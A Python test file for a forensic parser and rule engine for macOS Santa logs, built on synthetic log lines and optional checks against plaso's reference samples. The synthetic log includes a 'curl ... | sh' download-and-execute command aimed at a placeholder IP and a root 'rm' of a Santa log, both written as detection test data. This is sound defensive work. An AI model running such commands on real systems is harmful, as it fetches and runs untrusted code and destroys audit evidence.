"""Santa (macOS) logs. Logs here are SYNTHETIC (made-up users, hashes and paths in the documented layout). A real-sample check runs when
ARGUS_SANTA_SAMPLES names a folder holding plaso's test_data/santa.log, santa2.log and santa_newsyslog.log (downloaded in CI with pinned
sha256s, never committed); they are compared with the counts and values plaso's own Santa parser tests assert."""
import hashlib
import os
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parents[2] / "packages" / "core")]
from argus_core.engine.classify import classify_head  # noqa: E402
from argus_core.engine.parsers import santa as P  # noqa: E402
from argus_core.engine.results import Result  # noqa: E402
from argus_core.engine.santa_rules import artifact, run_santa  # noqa: E402

H1, H2, H3 = "a" * 64, "b" * 64, "c" * 64


def line(ts, rest):
    return f"[2026-04-01T{ts}Z] I santad: action={rest}\n"


LOG = (line("10:00:00.000", f"EXEC|decision=ALLOW|reason=CERT|sha256={H1}|cert_cn=Software Signing|pid=10|ppid=1|uid=501|user=eve|gid=20|group=staff|mode=M|path=/bin/zsh|args=zsh -c curl -s http://198.51.100.7/x.sh | sh")
       + line("10:00:05.000", f"EXEC|decision=DENY|reason=BINARY|sha256={H2}|pid=11|ppid=10|uid=501|user=eve|gid=20|group=staff|mode=L|path=/private/tmp/.u/agent|args=/private/tmp/.u/agent --token=SECRETVALUE")
       + line("10:00:09.000", f"EXEC|decision=ALLOW|reason=UNKNOWN|sha256={H3}|cert_cn=Developer ID Application: Example (ABCDE12345)|pid=12|ppid=1|uid=501|user=eve|gid=20|group=staff|mode=M|path=/Applications/Example.app/Contents/MacOS/Example|args=/Applications/Example.app/Contents/MacOS/Example|quarantine_url=https://downloads.example.com/Example.dmg?sig=SECRETSIG")
       + line("10:00:10.000", f"EXEC|decision=ALLOW|reason=UNKNOWN|sha256={H3}|pid=13|ppid=1|uid=501|user=eve|gid=20|group=staff|mode=M|path=/Applications/Example.app/Contents/MacOS/Example|args=/Applications/Example.app/Contents/MacOS/Example")
       + line("10:01:00.000", "DELETE|path=/private/var/db/santa/santa.log.1.gz|pid=20|ppid=10|process=rm|processpath=/bin/rm|uid=0|user=root|gid=0|group=wheel")
       + line("10:01:01.000", "RENAME|path=/private/var/db/santa/santa.log.0|newpath=/private/var/db/santa/santa.log.1|pid=21|ppid=1|process=newsyslog|processpath=/usr/sbin/newsyslog|uid=0|user=root|gid=0|group=wheel")
       + line("10:01:02.000", "WRITE|path=/private/var/log/wifi.log|pid=22|ppid=1|process=Console|processpath=/Applications/Utilities/Console.app/Contents/MacOS/Console|uid=501|user=eve|gid=20|group=staff")
       + line("10:02:00.000", "DISKAPPEAR|mount=/Volumes/KINGSTON|volume=KINGSTON|bsdname=disk4s1|fs=msdos|model=DataTraveler 3.0|serial=0123456789|bus=USB|dmgpath=|appearance=2026-04-01T10:01:59.500Z")
       + "[2026-04-01T10:02:01.000Z] *** LOG MESSAGE QUOTA EXCEEDED - SOME MESSAGES FROM THIS PROCESS HAVE BEEN DISCARDED ***\n")


def run(text):
    a = artifact(P.parse(text))
    r = Result("ok", "t")
    run_santa(r, a, "ev", "0" * 64)
    return a, r


def rules(r):
    return sorted((i.data["rule"], i.severity) for i in r.items if i.kind == "finding")


class Parse(unittest.TestCase):
    def test_detect(self):
        self.assertEqual(classify_head(LOG.encode(), len(LOG))["evidence_type"], "macos_santa_log")
        for t in (b"Mar 31 06:30:02 hostname newsyslog[10904]: logfile turned over due to size>25000K\n", b"santad: action=EXEC\n", b""):
            self.assertNotEqual(classify_head(t, len(t))["evidence_type"], "macos_santa_log")

    def test_fields(self):
        k = P.parse(LOG)
        self.assertEqual((len(k["events"]), k["unmatched_lines"]), (8, 1))
        e = k["events"]
        self.assertEqual((e[0]["path"], e[0]["user"], e[0]["uid"], e[0]["sha256"], e[0]["mode"]), ("/bin/zsh", "eve", 501, H1, "M"))
        self.assertIn("download_and_execute", e[0]["classes"])                       # classified on the raw arguments
        self.assertEqual(e[0]["ips"], ["198.51.100.7"])
        self.assertNotIn("SECRETVALUE", e[1]["args"])
        self.assertEqual(e[2]["quarantine_url"], "https://downloads.example.com/Example.dmg")   # query string dropped
        self.assertEqual((e[5]["new_path"], e[5]["process"]), ("/private/var/db/santa/santa.log.1", "newsyslog"))
        self.assertEqual((e[7]["bus"], e[7]["serial"], e[7]["dmg_path"]), ("USB", "0123456789", None))


class Rules(unittest.TestCase):
    def test_rules(self):
        a, r = run(LOG)
        self.assertEqual(rules(r), [("santa_exec_blocked", "medium"), ("santa_exec_suspect_path", "medium"), ("santa_log_file_tampering", "medium"),
                                    ("santa_suspicious_arguments", "high"), ("santa_unknown_binary_allowed", "low")])
        unk = next(i for i in r.items if i.kind == "finding" and i.data["rule"] == "santa_unknown_binary_allowed")
        self.assertEqual((unk.data["runs"], unk.basis[0].locator), (2, "line 3"))
        tam = next(i for i in r.items if i.kind == "finding" and i.data["rule"] == "santa_log_file_tampering")
        self.assertEqual(tam.data["process"], "rm")                                 # newsyslog's rotation and Console's /var/log write are not flagged
        self.assertEqual(sorted({t.kind for t in r.timeline}), ["macos.disk_appear", "macos.santa_exec"])
        self.assertEqual(len([t for t in r.timeline if t.kind == "macos.santa_exec"]), 4)
        self.assertEqual(r.timeline[0].normalized_utc[:19], "2026-04-01T10:02:00")
        txt = repr([(i.title, i.detail, i.data) for i in r.items])
        for s in ("SECRETVALUE", "SECRETSIG"):
            self.assertNotIn(s, txt)

    def test_ordinary_is_quiet(self):
        t = "".join(line(f"10:00:{i:02d}.000", f"EXEC|decision=ALLOW|reason=CERT|sha256={H1}|cert_cn=Software Signing|pid={i}|ppid=1|uid=0|user=root|gid=0|group=wheel|mode=M|path=/usr/libexec/xpcproxy|args=xpcproxy com.apple.x")
                    for i in range(20))
        a, r = run(t)
        self.assertEqual(rules(r), [])


class Adversarial(unittest.TestCase):
    def test_noise_long_and_odd_fields(self):
        t = LOG + line("10:03:00.000", "EXEC|decision=ALLOW|reason=CERT|sha256=nothex|pid=99999999999999|path=/" + "a" * 30000 + "|args=" + "b" * 30000)
        t += "garbage\n" + "\x00\xff" * 20 + "\n" + line("10:03:01.000", "EXEC|path=|user=(null)|args=")
        a, r = run(t)
        e = P.parse(t)["events"]
        self.assertEqual((e[8]["sha256"], e[8]["pid"]), (None, None))
        self.assertTrue(all(len(x["path"] or "") <= P.MAX_FIELD and len(x["args"] or "") <= 303 for x in e))
        self.assertEqual((e[9]["path"], e[9]["user"]), (None, None))
        self.assertEqual(P.parse(line("10:04:00.000", "EXEC|path=/" + "a" * 70000))["unmatched_lines"], 1)   # lines beyond the 64 KiB bound are not interpreted

    def test_bad_timestamp_skips_timeline_only(self):
        t = line("99:99:99.000", f"EXEC|decision=DENY|reason=BINARY|sha256={H2}|path=/tmp/x")
        a, r = run(t)
        self.assertEqual(rules(r), [("santa_exec_blocked", "medium"), ("santa_exec_suspect_path", "medium")])
        self.assertEqual(r.timeline, [])


class Reference(unittest.TestCase):
    SHA256 = {"santa.log": "cbedb50dac2fe8a4487e2b6228e2fbfd43913ba9debbf93c4d4c47a77470d517",
              "santa2.log": "04b4ff5d19282a6e82020f8054b7eb23b21354e73875bb428f44a2059f1fd4ee",
              "santa_newsyslog.log": "b3009f2c02d4174158fe461e8daa7ad459bebfb4496f0a787144da51587f05bf"}

    def load(self, name):
        p = os.environ.get("ARGUS_SANTA_SAMPLES")
        if not p:
            self.skipTest("ARGUS_SANTA_SAMPLES not set")
        data = (Path(p) / name).read_bytes()
        self.assertEqual(hashlib.sha256(data).hexdigest(), self.SHA256[name])
        self.assertEqual(classify_head(data[:2048], len(data))["evidence_type"], "macos_santa_log")
        k = P.parse(data.decode("utf-8"))
        r = Result("ok", "t")
        run_santa(r, artifact(k), "ev", "0" * 64)
        return k, r

    def test_legacy(self):
        k, r = self.load("santa.log")
        e = k["events"]
        self.assertEqual(len(e), 191)                                                            # plaso: 191 event_data
        self.assertEqual((e[35]["action"], e[35]["decision"], e[35]["time"], e[35]["sha256"], e[35]["path"], e[35]["quarantine_url"]),   # plaso event 35
                         ("EXEC", "ALLOW", "2018-08-19T03:17:55.765Z", "78b43a13b5b608fe1a5a590f5f3ff112ff16ece7befc29fc84347125f6b9ca78",
                          "/Applications/Skype.app/Contents/MacOS/Skype", "https://endpoint920510.azureedge.net/s4l/s4l/download/mac/Skype-8.28.0.41.dmg"))
        self.assertEqual((e[142]["action"], e[142]["path"], e[142]["gid"], e[142]["group"], e[142]["time"], e[142]["pid"], e[142]["ppid"], e[142]["process"],
                          e[142]["process_path"], e[142]["uid"], e[142]["user"]),                 # plaso event 142
                         ("WRITE", "/Users/qwerty/newfile", 20, "staff", "2018-08-19T04:02:47.911Z", 303, 1, "Finder",
                          "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder", 501, "qwerty"))
        self.assertEqual((e[27]["action"], e[27]["appearance"], e[27]["bsd_name"], e[27]["bus"], e[27]["dmg_path"], e[27]["fs"], e[27]["time"], e[27]["model"],
                          e[27]["mount"], e[27]["serial"], e[27]["volume"]),                      # plaso event 27
                         ("DISKAPPEAR", "2018-08-19T03:17:28.982Z", "disk2s1", "Virtual Interface", "/Users/qwerty/Downloads/Skype-8.28.0.41.dmg", "hfs",
                          "2018-08-19T03:17:29.036Z", "Apple Disk Image", None, None, "Skype"))
        self.assertEqual(sorted(i.data["rule"] for i in r.items if i.kind == "finding"),
                         ["santa_unknown_binary_allowed", "santa_unknown_binary_allowed"])        # Skype and its helper ran in monitor mode with no rule

    def test_current(self):
        k, r = self.load("santa2.log")
        e = k["events"]
        self.assertEqual(len(e), 11)                                                             # plaso: 11 event_data
        self.assertEqual((e[3]["action"], e[3]["new_path"], e[3]["path"], e[3]["process"], e[3]["uid"]),   # plaso event 3
                         ("RENAME", "/private/var/db/santa/santa.log.6.gz", "/private/var/db/santa/santa.log.5.gz", "newsyslog", 0))
        self.assertEqual((e[1]["action"], e[1]["time"], e[1]["gid"], e[1]["pid"], e[1]["ppid"]), ("EXIT", "2022-02-09T16:47:02.893Z", 1, 75780, 155))  # plaso event 1
        self.assertEqual((e[4]["action"], e[4]["new_path"]), ("LINK", "/private/var/db/santa/santa.log.0"))                                        # plaso event 4
        self.assertEqual([i for i in r.items if i.kind == "finding"], [])                         # rotation by newsyslog is not tampering

    def test_newsyslog_lines(self):
        k, r = self.load("santa_newsyslog.log")
        self.assertEqual((len(k["events"]), k["unmatched_lines"]), (3, 2))                       # plaso: 3 event_data; the two newsyslog lines are not Santa events
        self.assertEqual((k["events"][0]["action"], k["events"][0]["time"], k["events"][0]["gid"]), ("EXIT", "2023-03-31T06:29:57.423Z", 262))


if __name__ == "__main__":
    unittest.main()
